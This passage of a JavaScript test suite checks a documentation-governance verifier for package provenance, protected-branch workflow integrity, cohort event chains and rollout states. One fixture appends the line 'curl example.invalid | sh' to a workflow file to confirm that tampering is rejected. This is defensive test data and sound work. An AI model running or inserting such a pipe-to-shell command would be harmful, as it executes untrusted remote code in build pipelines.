        raw.attestations[0].predicateType = "https://example.invalid/forged";
        return raw;
      },
    }),
    /raw registry attestation differs from the cryptographically verified audit bundle/u,
  );
});

test("rejects deleted and recreated provenance repositories with the same name", async () => {
  const candidate = registry();
  const record = candidate.cohorts[0];
  const adapters = verifierAdapters(record);
  await assert.rejects(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, {
      ...adapters,
      getRepository: async (repository) =>
        repository === "agent-teams-ai/engineering-foundation"
          ? { id: 999999999, full_name: repository, default_branch: "main" }
          : adapters.getRepository(repository),
    }),
    /provenance source is not on its protected main branch/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(candidate, registrySchema, record.cohort_id, {
      ...adapters,
      getWorkflowRun: async (repository, runId, attempt) => {
        const run = await adapters.getWorkflowRun(repository, runId, attempt);
        return repository === "agent-teams-ai/engineering-foundation"
          ? { ...run, repository: { ...run.repository, id: 999999999 } }
          : run;
      },
    }),
    /live release workflow run does not bind/u,
  );
});

test("rejects a workflow with appended commands when its blob differs from protected default", async () => {
  const candidate = registry();
  const record = candidate.cohorts[0];
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getWorkflowBlob: async (entry) =>
          entry.revision === record.reusable_workflow.revision
            ? record.reusable_workflow.blob_sha
            : "f".repeat(40),
        getWorkflowSource: async () =>
          Buffer.concat([
            qualifiedWorkflowSource,
            Buffer.from("\n# attacker-appended-command: curl example.invalid | sh\n"),
          ]),
      }),
    ),
    /exact current protected-default-branch workflow/u,
  );
});

test("rejects reusable workflow authority outside the protected default branch", async () => {
  const candidate = registry();
  const record = candidate.cohorts[0];
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        getDefaultBranch: async (repository) => ({
          protected: repository !== record.reusable_workflow.repository,
          commit: { sha: "1".repeat(40) },
        }),
      }),
    ),
    /default branch is not protected/u,
  );
  await assert.rejects(
    verifyDocsCohortEvidence(
      candidate,
      registrySchema,
      record.cohort_id,
      verifierAdapters(record, {
        isDefaultBranchAncestor: async (repository) =>
          repository !== record.reusable_workflow.repository,
      }),
    ),
    /not merged into its protected default branch/u,
  );
});

test("RECOMMENDED promotion re-verifies CANARY evidence from an earlier PR", async () => {
  const previous = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
  ]);
  const current = structuredClone(previous);
  const event = {
    sequence: current.events.length + 1,
    cohort_id: current.cohorts[0].cohort_id,
    state: "RECOMMENDED",
    effective_at: "2026-08-18T02:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/recommended.json"],
    canary_evidence: [],
    previous_event_digest: current.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  current.events.push(event);
  await assert.rejects(
    verifyChangedDocsCohortEvidence(
      previous,
      current,
      registrySchema,
      verifierAdapters(current.cohorts[0], {
        getCheckRuns: async () => [],
      }),
    ),
    /hosted canary check/u,
  );
});

test("live-verifies admitted default-branch evidence against consumer bytes", async () => {
  const candidateRegistry = registry();
  const record = candidateRegistry.cohorts[0];
  const qualification = candidateRegistry.events.find(({ state }) => state === "QUALIFIED");
  const policy = policyWithoutLiveCohortBindings();
  const consumer = policy.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  Object.assign(consumer, {
    cohort_binding_status: "bound",
    desired_cohort_id: record.cohort_id,
    observed_cohort_id: record.cohort_id,
    observed_cohort_record_digest: record.record_digest,
    observed_cohort_event_digest: qualification.event_digest,
    exact_foundation_version: record.packages[0].version,
    exact_package_version: record.packages[1].version,
    reusable_workflow_revision: record.reusable_workflow.revision,
    required_check_context: "docs-protocol / docs-protocol-check",
    observed_default_branch_evidence: defaultBranchEvidence(
      consumer.repository,
      consumer.qualification.observed_revision,
    ),
  });
  const evidence = consumer.observed_default_branch_evidence;
  const projection = Buffer.from(
    JSON.stringify({
      cohortId: record.cohort_id,
      cohortAuthority: {
        recordDigest: record.record_digest,
        qualificationEventDigest: qualification.event_digest,
      },
    }),
  );
  const repeatedExactSuccess = {
    id: evidence.check_run_id - 1,
    head_sha: evidence.revision,
    name: evidence.required_context,
    app: { id: evidence.integration_id },
    conclusion: "success",
    html_url: `https://github.com/${consumer.repository}/actions/runs/122/job/${evidence.check_run_id - 1}`,
  };
  const adapters = {
    asOf: "2026-08-18T00:00:00Z",
    getRepository: async () => ({
      id: consumer.repository_id,
      full_name: consumer.repository,
      default_branch: evidence.default_branch,
      private: false,
    }),
    getDefaultBranchHead: async () => evidence.revision,
    getCheckRuns: async () => [
      repeatedExactSuccess,
      {
        id: evidence.check_run_id,
        head_sha: evidence.revision,
        name: evidence.required_context,
        app: { id: evidence.integration_id },
        conclusion: "success",
        html_url: evidence.check_run_url,
      },
    ],
    getWorkflowRun: async () => ({
      id: evidence.workflow_run_id,
      workflow_id: evidence.workflow_id,
      head_sha: evidence.revision,
      head_branch: evidence.default_branch,
      event: "push",
      conclusion: "success",
      path: evidence.caller_workflow_path,
      repository: { id: consumer.repository_id, full_name: consumer.repository },
    }),
    readRepositoryFile: async (_repository, path) =>
      path.endsWith("managed-state.json")
        ? projection
        : Buffer.from(
            `uses: ${record.reusable_workflow.repository}/${record.reusable_workflow.path}@${record.reusable_workflow.revision}\n`,
          ),
  };
  assert.deepEqual(
    (await verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, adapters))
      .historical_verified,
    [consumer.repository_id],
  );
  for (const conclusion of ["failure", "cancelled", "neutral"]) {
    await assert.rejects(
      verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
        ...adapters,
        getCheckRuns: async () => [
          ...(await adapters.getCheckRuns()),
          {
            ...repeatedExactSuccess,
            id: repeatedExactSuccess.id - 1,
            conclusion,
            html_url: `https://github.com/${consumer.repository}/actions/runs/121/job/${repeatedExactSuccess.id - 1}`,
          },
        ],
      }),
      /every decisive admitted check to succeed/u,
    );
  }
  let exactCheckReads = 0;
  await assert.rejects(
    verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
      ...adapters,
      getCheckRuns: async () => {
        exactCheckReads += 1;
        const checks = await adapters.getCheckRuns();
        return exactCheckReads < 4 ? checks : checks.slice(1);
      },
    }),
    /complete decisive admitted check set changed/u,
  );
  const priorJobToken = process.env.GH_TOKEN;
  const priorCredential = process.env.DOCS_GOVERNANCE_READ_TOKEN;
  delete process.env.GH_TOKEN;
  delete process.env.DOCS_GOVERNANCE_READ_TOKEN;
  try {
    await assert.rejects(
      verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
        ...adapters,
        requireCredential: true,
      }),
      /requires a job-scoped GH_TOKEN/u,
    );
    process.env.GH_TOKEN = "job-token";
    assert.deepEqual(
      (
        await verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
          ...adapters,
          requireCredential: true,
        })
      ).historical_verified,
      [consumer.repository_id],
    );
    const privateAdapters = {
      ...adapters,
      requireCredential: true,
      getRepository: async () => ({
        id: consumer.repository_id,
        full_name: consumer.repository,
        default_branch: evidence.default_branch,
        private: true,
      }),
    };
    await assert.rejects(
      verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, privateAdapters),
      /private live admission requires DOCS_GOVERNANCE_READ_TOKEN/u,
    );
    process.env.GH_TOKEN = "dedicated-token";
    process.env.DOCS_GOVERNANCE_READ_TOKEN = "dedicated-token";
    assert.deepEqual(
      (
        await verifyDocsAdmissionEvidence(
          policy,
          candidateRegistry,
          registrySchema,
          privateAdapters,
        )
      ).historical_verified,
      [consumer.repository_id],
    );
  } finally {
    if (priorJobToken === undefined) delete process.env.GH_TOKEN;
    else process.env.GH_TOKEN = priorJobToken;
    if (priorCredential !== undefined) {
      process.env.DOCS_GOVERNANCE_READ_TOKEN = priorCredential;
    } else {
      delete process.env.DOCS_GOVERNANCE_READ_TOKEN;
    }
  }
  const currentRevision = "9".repeat(40);
  const currentCheck = {
    id: 654,
    head_sha: currentRevision,
    name: evidence.required_context,
    app: { id: evidence.integration_id },
    conclusion: "success",
    html_url: `https://github.com/${consumer.repository}/actions/runs/321/job/654`,
  };
  const repeatedCurrentSuccess = {
    ...currentCheck,
    id: currentCheck.id - 1,
    html_url: `https://github.com/${consumer.repository}/actions/runs/320/job/${currentCheck.id - 1}`,
  };
  const advancedAdapters = {
    ...adapters,
    getDefaultBranchHead: async () => currentRevision,
    isCommitAncestor: async (_repository, ancestor, descendant) =>
      ancestor === evidence.revision && descendant === currentRevision,
    getCheckRuns: async (_repository, revision) =>
      revision === evidence.revision
        ? adapters.getCheckRuns()
        : [currentCheck, repeatedCurrentSuccess],
    getWorkflowRun: async (_repository, runId) =>
      runId === evidence.workflow_run_id
        ? adapters.getWorkflowRun()
        : {
            id: 321,
            workflow_id: evidence.workflow_id,
            head_sha: currentRevision,
            head_branch: evidence.default_branch,
            event: "push",
            conclusion: "success",
            path: evidence.caller_workflow_path,
            repository: { id: consumer.repository_id, full_name: consumer.repository },
          },
  };
  assert.deepEqual(
    (await verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, advancedAdapters))
      .historical_verified,
    [consumer.repository_id],
  );
  await assert.rejects(
    verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
      ...advancedAdapters,
      isCommitAncestor: async () => false,
    }),
    /not an ancestor/u,
  );
  await assert.rejects(
    verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
      ...advancedAdapters,
      getCheckRuns: async (_repository, revision) =>
        revision === evidence.revision ? adapters.getCheckRuns() : [],
    }),
    /every decisive admitted check to succeed/u,
  );
  await assert.rejects(
    verifyDocsAdmissionEvidence(policy, candidateRegistry, registrySchema, {
      ...advancedAdapters,
      getCheckRuns: async (_repository, revision) =>
        revision === evidence.revision
          ? adapters.getCheckRuns()
          : [currentCheck, { ...repeatedCurrentSuccess, conclusion: "failure" }],
    }),
    /every decisive admitted check to succeed/u,
  );
});

test("emergency suspension and withdrawal remain available while npm and GitHub are offline", async () => {
  const previous = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const current = structuredClone(previous);
  const event = {
    sequence: current.events.length + 1,
    cohort_id: current.cohorts[0].cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/suspension.json"],
    canary_evidence: [],
    previous_event_digest: current.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  current.events.push(event);
  const withdrawal = {
    ...event,
    sequence: event.sequence + 1,
    state: "WITHDRAWN",
    effective_at: "2026-08-18T03:01:00Z",
    evidence_references: ["governance/evidence/withdrawal.json"],
    previous_event_digest: event.event_digest,
  };
  withdrawal.event_digest = cohortEventDigest(withdrawal);
  current.events.push(withdrawal);
  const record = current.cohorts[0];
  const online = verifierAdapters(record, { asOf: "2026-08-18T03:01:00Z" });
  const offline = Object.fromEntries(
    Object.entries(online).map(([name, value]) => [
      name,
      typeof value === "function"
        ? async () => {
            throw new Error(`${name} unavailable`);
          }
        : value,
    ]),
  );
  await assert.doesNotReject(
    verifyChangedDocsCohortEvidence(previous, current, registrySchema, offline),
  );
});

test("renders each caller authority placeholder exactly once", () => {
  const workflow = cohort().reusable_workflow;
  const rendered = renderCallerWorkflowTemplate(
    Buffer.from(ASSET_CONTENTS["assets/docs-protocol.yml"]),
    workflow,
  );
  assert.equal(
    `sha256:${createHash("sha256").update(rendered).digest("hex")}`,
    renderedCallerDigest(),
  );
  for (const invalid of [
    ASSET_CONTENTS["assets/docs-protocol.yml"].replace("{{REUSABLE_WORKFLOW_PATH}}", "static.yml"),
    `${ASSET_CONTENTS["assets/docs-protocol.yml"]}# {{REUSABLE_WORKFLOW_REVISION}}\n`,
    ASSET_CONTENTS["assets/docs-protocol.yml"].replace(
      "{{REUSABLE_WORKFLOW_PATH}}",
      "{{UNTRUSTED_INJECTION}}",
    ),
  ]) {
    assert.throws(
      () => renderCallerWorkflowTemplate(Buffer.from(invalid), workflow),
      /each exact authority placeholder once/u,
    );
  }
});

test("renders the cross-repository packed producer caller fixture", () => {
  const workflow = cohort().reusable_workflow;
  const rendered = renderCallerWorkflowTemplate(producerCallerFixture, workflow).toString("utf8");
  assert.match(
    rendered,
    new RegExp(`uses: ${workflow.repository}/${workflow.path}@${workflow.revision}`, "u"),
  );
  assert.doesNotMatch(rendered, /\{\{/u);
});

test("rejects a concurrent append made from a stale event prefix", () => {
  const base = registry();
  const stale = structuredClone(base);
  stale.events.splice(2, 0, structuredClone(stale.events[1]));
  assert.throws(() => assertDocsCohortAppendOnly(base, stale), /immutable/u);
});

test("treats Cohort IDs as opaque while append position remains immutable", () => {
  const previous = authoritativeRegistryThrough("docs-2026-08-28-stable9.1", "RECOMMENDED");
  const current = structuredClone(previous);
  const predecessor = current.cohorts.at(-1);
  const successor = structuredClone(predecessor);
  Object.assign(successor, {
    cohort_id: "docs-2026-08-28-stable10",
    eligible_after: "2026-08-28T16:42:00Z",
    upgrade_from: [predecessor.cohort_id],
    rollback_to: [predecessor.cohort_id],
  });
  successor.record_digest = cohortRecordDigest(successor);
  current.cohorts.push(successor);
  const event = {
    sequence: current.events.length + 1,
    cohort_id: successor.cohort_id,
    state: "PUBLISHED_UNQUALIFIED",
    effective_at: successor.packages.at(-1).published_at,
    support_until: null,
    evidence_references: ["governance/evidence/docs-cohorts/stable10-published.json"],
    canary_evidence: [],
    previous_event_digest: current.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  current.events.push(event);
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(current, registrySchema, { asOf: successor.eligible_after }),
  );
  assert.doesNotThrow(() => assertDocsCohortAppendOnly(previous, current));

  const reordered = structuredClone(current);
  [reordered.cohorts[0], reordered.cohorts[1]] = [reordered.cohorts[1], reordered.cohorts[0]];
  assert.throws(() => assertDocsCohortAppendOnly(previous, reordered), /immutable/u);
});

test("records a suspended observed binding while consumer gates fail closed", () => {
  const suspended = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const terminal = {
    sequence: suspended.events.length + 1,
    cohort_id: suspended.cohorts[0].cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/suspension.json"],
    canary_evidence: [],
    previous_event_digest: suspended.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  terminal.event_digest = cohortEventDigest(terminal);
  suspended.events.push(terminal);
  const policy = policyWithoutLiveCohortBindings();
  const consumer = policy.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  const record = suspended.cohorts[0];
  consumer.cohort_binding_status = "bound";
  consumer.desired_cohort_id = record.cohort_id;
  consumer.observed_cohort_id = record.cohort_id;
  consumer.observed_cohort_record_digest = record.record_digest;
  consumer.observed_cohort_event_digest = suspended.events.find(
    ({ state }) => state === "QUALIFIED",
  ).event_digest;
  consumer.exact_foundation_version = record.packages[0].version;
  consumer.exact_package_version = record.packages[1].version;
  consumer.reusable_workflow_revision = record.reusable_workflow.revision;
  consumer.required_check_context = "docs-protocol / docs-protocol-check";
  consumer.observed_default_branch_evidence = defaultBranchEvidence(
    consumer.repository,
    consumer.qualification.observed_revision,
  );
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(suspended, exceptions, policy, securityPolicy, {
      asOf: "2026-08-18T03:00:00Z",
    }),
  );
  consumer.repository_lifecycle = "archived";
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(suspended, exceptions, policy, securityPolicy, {
      asOf: "2026-08-18T03:00:00Z",
    }),
  );
});

test("permits SUPERSEDED support window then explicit SUPPORT_ENDED", () => {
  const candidate = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const append = (state, effectiveAt, supportUntil = null) => {
    const event = {
      sequence: candidate.events.length + 1,
      cohort_id: candidate.cohorts[0].cohort_id,
      state,
      effective_at: effectiveAt,
      support_until: supportUntil,
      evidence_references: [`governance/evidence/${state.toLowerCase()}.json`],
      canary_evidence: [],
      previous_event_digest: candidate.events.at(-1).event_digest,
      event_digest: `sha256:${"0".repeat(64)}`,
    };
    event.event_digest = cohortEventDigest(event);
    candidate.events.push(event);
  };
  append("SUPERSEDED", "2026-08-18T03:00:00Z", "2026-09-18T03:00:00Z");
  append("SUPPORT_ENDED", "2026-09-18T03:00:00Z");
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(candidate, registrySchema, { asOf: "2026-09-18T03:00:00Z" }),
  );

  const early = structuredClone(candidate);
  early.events.at(-1).effective_at = "2026-09-18T02:59:59Z";
  early.events.at(-1).event_digest = cohortEventDigest(early.events.at(-1));
  assert.throws(
    () => validateDocsQualifiedCohorts(early, registrySchema, { asOf: "2026-09-18T03:00:00Z" }),
    /cannot end support before/u,
  );
});

test("keeps immutable historical canary identity independent from current active inventory", () => {
  const candidate = registry();
  candidate.cohorts[0].canary_repositories = [
    {
      repository_id: 1316243981,
      repository: "agent-teams-ai/.github",
    },
  ];
  candidate.cohorts[0].record_digest = cohortRecordDigest(candidate.cohorts[0]);
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(
      candidate,
      exceptions,
      policyWithoutLiveCohortBindings(),
      securityPolicy,
      { asOf: "2026-08-18T00:00:00Z" },
    ),
  );
});

test("breaks the bootstrap cycle with a desired-only admission candidate", () => {
  const candidateRegistry = registry();
  const policy = policyWithoutLiveCohortBindings();
  const consumer = policy.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  Object.assign(consumer, {
    admission_status: "admission_candidate",
    exact_package_version: null,
    exact_foundation_version: null,
    cohort_binding_status: "bootstrap_pending",
    desired_cohort_id: candidateRegistry.cohorts[0].cohort_id,
    observed_cohort_id: null,
    observed_cohort_record_digest: null,
    observed_cohort_event_digest: null,
    reusable_workflow_revision: null,
    required_check_context: "docs-protocol / docs-protocol-check",
    observed_default_branch_evidence: null,
    qualification: { status: "not_qualified", observed_revision: null, evidence_paths: [] },
  });
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(candidateRegistry, exceptions, policy, securityPolicy, {
      asOf: "2026-08-18T00:00:00Z",
    }),
  );

  consumer.admission_status = "admitted";
  consumer.cohort_binding_status = "bound";
  assert.throws(
    () =>
      validateDocsGovernanceReferences(candidateRegistry, exceptions, policy, securityPolicy, {
        asOf: "2026-08-18T00:00:00Z",
      }),
    /default-branch green evidence/u,
  );
});

test("permits desired/observed staging only across an explicit migration edge", () => {
  const staged = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const appendEvent = (cohortId, state, effectiveAt) => {
    const event = {
      sequence: staged.events.length + 1,
      cohort_id: cohortId,
      state,
      effective_at: effectiveAt,
      support_until: state === "SUPERSEDED" ? "2026-09-18T03:00:00Z" : null,
      evidence_references: [`governance/evidence/${staged.events.length + 1}.json`],
      canary_evidence: [],
      previous_event_digest: staged.events.at(-1).event_digest,
      event_digest: `sha256:${"0".repeat(64)}`,
    };
    event.event_digest = cohortEventDigest(event);
    staged.events.push(event);
  };
  appendEvent(staged.cohorts[0].cohort_id, "SUPERSEDED", "2026-08-18T03:00:00Z");
  const successor = structuredClone(staged.cohorts[0]);
  successor.cohort_id = "docs-2026-08-19-rc2";
  successor.upgrade_from = [staged.cohorts[0].cohort_id];
  successor.rollback_to = [staged.cohorts[0].cohort_id];
  successor.eligible_after = "2026-08-19T04:00:00Z";
  successor.reusable_workflow.revision = "8".repeat(40);
  successor.reusable_workflow.blob_sha = "9".repeat(40);
  for (const [index, entry] of successor.packages.entries()) {
    entry.version = index === 0 ? "0.19.0-rc.0" : "0.3.0-rc.0";
    entry.published_at = "2026-08-18T04:00:00Z";
    entry.provenance.registry_attestation_url = `https://registry.npmjs.org/-/npm/v1/attestations/${entry.name.replace("/", "%2f")}@${entry.version}`;
  }
  successor.record_digest = cohortRecordDigest(successor);
  staged.cohorts.push(successor);
  appendEvent(successor.cohort_id, "PUBLISHED_UNQUALIFIED", "2026-08-18T04:00:00Z");
  appendEvent(successor.cohort_id, "VERIFIED", "2026-08-18T05:00:00Z");
  appendEvent(successor.cohort_id, "COOLDOWN", "2026-08-18T06:00:00Z");
  appendEvent(successor.cohort_id, "QUALIFIED", "2026-08-19T04:00:00Z");
  const policy = policyWithoutLiveCohortBindings();
  const consumer = policy.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  const observed = staged.cohorts[0];
  consumer.cohort_binding_status = "rollout_pending";
  consumer.desired_cohort_id = successor.cohort_id;
  consumer.observed_cohort_id = observed.cohort_id;
  consumer.observed_cohort_record_digest = observed.record_digest;
  consumer.observed_cohort_event_digest = staged.events.find(
    ({ cohort_id, state }) => cohort_id === observed.cohort_id && state === "QUALIFIED",
  ).event_digest;
  consumer.exact_foundation_version = observed.packages[0].version;
  consumer.exact_package_version = observed.packages[1].version;
  consumer.reusable_workflow_revision = observed.reusable_workflow.revision;
  consumer.required_check_context = "docs-protocol / docs-protocol-check";
  consumer.observed_default_branch_evidence = defaultBranchEvidence(
    consumer.repository,
    consumer.qualification.observed_revision,
  );
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(staged, exceptions, policy, securityPolicy, {
      asOf: "2026-08-19T04:00:00Z",
    }),
  );
  assert.throws(
    () =>
      validateDocsGovernanceReferences(staged, exceptions, policy, securityPolicy, {
        asOf: "2026-09-18T03:00:00Z",
      }),
    /no longer supported/u,
  );

  const suspendedUpgrade = structuredClone(staged);
  const suspendedUpgradeEvent = {
    sequence: suspendedUpgrade.events.length + 1,
    cohort_id: observed.cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-19T05:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/observed-suspension.json"],
    canary_evidence: [],
    previous_event_digest: suspendedUpgrade.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  suspendedUpgradeEvent.event_digest = cohortEventDigest(suspendedUpgradeEvent);
  suspendedUpgrade.events.push(suspendedUpgradeEvent);
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(suspendedUpgrade, exceptions, policy, securityPolicy, {
      asOf: "2026-08-19T05:00:00Z",
    }),
  );

  const unauthorized = structuredClone(policy);
  const secondConsumer = unauthorized.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/extension-foundation",
  );
  Object.assign(secondConsumer, {
    repository_lifecycle: "active",
    cohort_binding_status: "rollout_pending",
    desired_cohort_id: successor.cohort_id,
    observed_cohort_id: observed.cohort_id,
    observed_cohort_record_digest: observed.record_digest,
    observed_cohort_event_digest: consumer.observed_cohort_event_digest,
    exact_foundation_version: observed.packages[0].version,
    exact_package_version: observed.packages[1].version,
    reusable_workflow_revision: observed.reusable_workflow.revision,
    required_check_context: "docs-protocol / docs-protocol-check",
    observed_default_branch_evidence: defaultBranchEvidence(
      secondConsumer.repository,
      secondConsumer.qualification.observed_revision,
    ),
  });
  assert.throws(
    () =>
      validateDocsGovernanceReferences(staged, exceptions, unauthorized, securityPolicy, {
        asOf: "2026-08-19T04:00:00Z",
      }),
    /Parallel organization-owned rollouts to the same Cohort require a RECOMMENDED Cohort/u,
  );

  // A distinct qualified target has its own canary budget, not a fleet-wide lock.
  const independentTarget = structuredClone(successor);
  independentTarget.cohort_id = "docs-2026-08-19-rc3";
  independentTarget.canary_repositories = [
    { repository_id: secondConsumer.repository_id, repository: secondConsumer.repository },
  ];
  independentTarget.record_digest = cohortRecordDigest(independentTarget);
  staged.cohorts.push(independentTarget);
  appendEvent(independentTarget.cohort_id, "PUBLISHED_UNQUALIFIED", "2026-08-18T04:00:00Z");
  appendEvent(independentTarget.cohort_id, "VERIFIED", "2026-08-18T05:00:00Z");
  appendEvent(independentTarget.cohort_id, "COOLDOWN", "2026-08-18T06:00:00Z");
  appendEvent(independentTarget.cohort_id, "QUALIFIED", "2026-08-19T04:00:00Z");
  const independent = structuredClone(unauthorized);
  independent.repositories.find(
    ({ repository_id }) => repository_id === secondConsumer.repository_id,
  ).desired_cohort_id = independentTarget.cohort_id;
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(staged, exceptions, independent, securityPolicy, {
      asOf: "2026-08-19T04:00:00Z",
    }),
  );
  const wrongCanary = structuredClone(independent);
  wrongCanary.repositories.find(
    ({ repository_id }) => repository_id === consumer.repository_id,
  ).desired_cohort_id = independentTarget.cohort_id;
  wrongCanary.repositories.find(
    ({ repository_id }) => repository_id === secondConsumer.repository_id,
  ).desired_cohort_id = successor.cohort_id;
  assert.throws(
    () =>
      validateDocsGovernanceReferences(staged, exceptions, wrongCanary, securityPolicy, {
        asOf: "2026-08-19T04:00:00Z",
      }),
    /rollout target is not currently selectable/u,
  );

  const rollback = structuredClone(policy);
  const rollbackConsumer = rollback.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  const successorQualification = staged.events.find(
    ({ cohort_id: cohortId, state }) => cohortId === successor.cohort_id && state === "QUALIFIED",
  );
  Object.assign(rollbackConsumer, {
    cohort_binding_status: "rollout_pending",
    desired_cohort_id: observed.cohort_id,
    observed_cohort_id: successor.cohort_id,
    observed_cohort_record_digest: successor.record_digest,
    observed_cohort_event_digest: successorQualification.event_digest,
    exact_foundation_version: successor.packages[0].version,
    exact_package_version: successor.packages[1].version,
    reusable_workflow_revision: successor.reusable_workflow.revision,
    observed_default_branch_evidence: defaultBranchEvidence(
      rollbackConsumer.repository,
      rollbackConsumer.qualification.observed_revision,
    ),
  });
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(staged, exceptions, rollback, securityPolicy, {
      asOf: "2026-08-19T04:00:00Z",
    }),
  );

  const suspendedSource = structuredClone(staged);
  const suspension = {
    sequence: suspendedSource.events.length + 1,
    cohort_id: successor.cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-19T05:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/successor-suspension.json"],
    canary_evidence: [],
    previous_event_digest: suspendedSource.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  suspension.event_digest = cohortEventDigest(suspension);
  suspendedSource.events.push(suspension);
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(suspendedSource, exceptions, rollback, securityPolicy, {
      asOf: "2026-08-19T05:00:00Z",
    }),
  );

  successor.upgrade_from = [];
  successor.record_digest = cohortRecordDigest(successor);
  assert.throws(
    () =>
      validateDocsGovernanceReferences(staged, exceptions, policy, securityPolicy, {
        asOf: "2026-08-19T04:00:00Z",
      }),
    /explicit (?:migration|upgrade)/u,
  );
});

test("allows a parallel rollout wave only after the target is RECOMMENDED", () => {
  const targetCohortId = "docs-2026-08-28-stable9.1";
  const observedCohortId = "docs-2026-08-28-stable8";
  const recommended = authoritativeRegistryThrough(targetCohortId, "RECOMMENDED");
  const observed = recommended.cohorts.find(
    ({ cohort_id: cohortId }) => cohortId === observedCohortId,
  );
  const qualification = recommended.events.find(
    ({ cohort_id: cohortId, state }) => cohortId === observedCohortId && state === "QUALIFIED",
  );
  assert.ok(observed);
  assert.ok(qualification);
  const packageByName = new Map(observed.packages.map((entry) => [entry.name, entry]));
  const policy = policyWithoutLiveCohortBindings();
  const rollouts = ["agent-runtime", "extension-foundation"].map((name) => {
    const repository = policy.repositories.find(
      ({ repository: repositoryName }) => repositoryName === `agent-teams-ai/${name}`,
    );
    assert.ok(repository, `Missing synthetic rollout repository ${name}`);
    return repository;
  });
  for (const repository of rollouts) {
    Object.assign(repository, {
      repository_lifecycle: "active",
      admission_status: "admitted",
      cohort_binding_status: "rollout_pending",
      desired_cohort_id: targetCohortId,
      observed_cohort_id: observedCohortId,
      observed_cohort_record_digest: observed.record_digest,
      observed_cohort_event_digest: qualification.event_digest,
      exact_foundation_version: packageByName.get("@agent-teams/engineering-foundation").version,
      exact_package_version: packageByName.get("@agent-teams/docs-protocol").version,
      reusable_workflow_revision: observed.reusable_workflow.revision,
      required_check_context: "docs-protocol / docs-protocol-check",
      observed_default_branch_evidence: defaultBranchEvidence(
        repository.repository,
        repository.qualification.observed_revision,
      ),
    });
  }
  const recommendation = recommended.events.find(
    ({ cohort_id: cohortId, state }) => cohortId === targetCohortId && state === "RECOMMENDED",
  );
  assert.doesNotThrow(() =>
    validateDocsGovernanceReferences(recommended, exceptions, policy, securityPolicy, {
      asOf: recommendation.effective_at,
    }),
  );

  const canaryOnly = authoritativeRegistryThrough(targetCohortId, "CANARY");
  const canary = canaryOnly.events.find(
    ({ cohort_id: cohortId, state }) => cohortId === targetCohortId && state === "CANARY",
  );
  assert.throws(
    () =>
      validateDocsGovernanceReferences(canaryOnly, exceptions, policy, securityPolicy, {
        asOf: canary.effective_at,
      }),
    /Parallel organization-owned rollouts to the same Cohort require a RECOMMENDED Cohort/u,
  );
});

// Real verifier adapters, synthetic immutable records; these are not publication receipts.
test("generation3 live verifier selects adapter assets, all seven edges and exact closure v2", async () => {
  const f = cohortV2EvidenceFixture(3);
  await assert.doesNotReject(
    verifyChangedDocsCohortEvidence(f.previous, f.registry, registrySchema, f.adapters),
  );
